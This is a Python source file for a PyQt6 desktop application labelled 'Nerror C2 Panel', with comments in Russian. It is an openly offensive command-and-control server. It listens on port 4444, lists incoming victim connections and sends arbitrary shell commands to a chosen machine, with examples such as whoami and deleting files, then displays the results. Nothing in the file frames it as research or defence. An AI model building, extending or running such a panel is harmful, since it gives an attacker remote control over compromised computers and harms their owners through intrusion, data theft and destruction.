import sys
import socket
import threading
from PyQt6.QtWidgets import (QApplication, QMainWindow, QWidget, QVBoxLayout, 
                             QHBoxLayout, QListWidget, QTextEdit, QLineEdit, QPushButton, QLabel)
from PyQt6.QtCore import Qt, pyqtSignal

class C2Server(QMainWindow):
    client_connected = pyqtSignal(str, socket.socket)
    
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Nerror C2 Panel")
        self.resize(800, 600)
        self.setStyleSheet("background-color: #0a0a0a; color: #00ff00; font-family: Consolas;")

        self.clients = {} # {ip: socket}
        self.selected_client = None

        main_widget = QWidget()
        layout = QHBoxLayout()

        # Левая панель (Список клиентов)
        left_panel = QVBoxLayout()
        left_panel.addWidget(QLabel("Connected Devices:"))
        self.client_list = QListWidget()
        self.client_list.setStyleSheet("background-color: #1a1a1a; color: #00ff00;")
        self.client_list.itemClicked.connect(self.select_client)
        left_panel.addWidget(self.client_list)
        layout.addLayout(left_panel, 1)

        # Правая панель (Терминал)
        right_panel = QVBoxLayout()
        right_panel.addWidget(QLabel("Terminal:"))
        self.console = QTextEdit()
        self.console.setReadOnly(True)
        self.console.setStyleSheet("background-color: #000; color: #00ff00;")
        right_panel.addWidget(self.console)

        cmd_layout = QHBoxLayout()
        self.cmd_input = QLineEdit()
        self.cmd_input.setPlaceholderText("Enter command (e.g., dir, whoami, del file.txt)...")
        self.cmd_input.returnPressed.connect(self.send_command)
        cmd_layout.addWidget(self.cmd_input)
        
        self.send_btn = QPushButton("Send")
        self.send_btn.clicked.connect(self.send_command)
        cmd_layout.addWidget(self.send_btn)
        right_panel.addLayout(cmd_layout)

        layout.addLayout(right_panel, 3)
        main_widget.setLayout(layout)
        self.setCentralWidget(main_widget)

        # Запуск сервера
        self.server_thread = threading.Thread(target=self.start_server, daemon=True)
        self.server_thread.start()
        self.client_connected.connect(self.add_client)

    def start_server(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.bind(("0.0.0.0", 4444))
        server.listen(5)
        self.console.append("[*] Server listening on port 4444...")
        
        while True:
            client, addr = server.accept()
            self.client_connected.emit(str(addr[0]), client)

    def add_client(self, ip, client_socket):
        self.clients[ip] = client_socket
        self.client_list.addItem(ip)
        self.console.append(f"[+] New connection from {ip}")

    def select_client(self, item):
        self.selected_client = item.text()
        self.console.append(f"[*] Selected {self.selected_client}")

    def send_command(self):
        if not self.selected_client:
            self.console.append("[!] Select a client first.")
            return
        
        cmd = self.cmd_input.text()
        self.cmd_input.clear()
        self.console.append(f"> {cmd}")
        
        try:
            sock = self.clients[self.selected_client]
            sock.send(cmd.encode('utf-8'))
            # Получаем ответ (упрощенно, для больших файлов нужен буфер)
            response = sock.recv(4096).decode('utf-8', errors='ignore')
            self.console.append(response)
        except Exception as e:
            self.console.append(f"[!] Error: {e}")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = C2Server()
    window.show()
    sys.exit(app.exec())
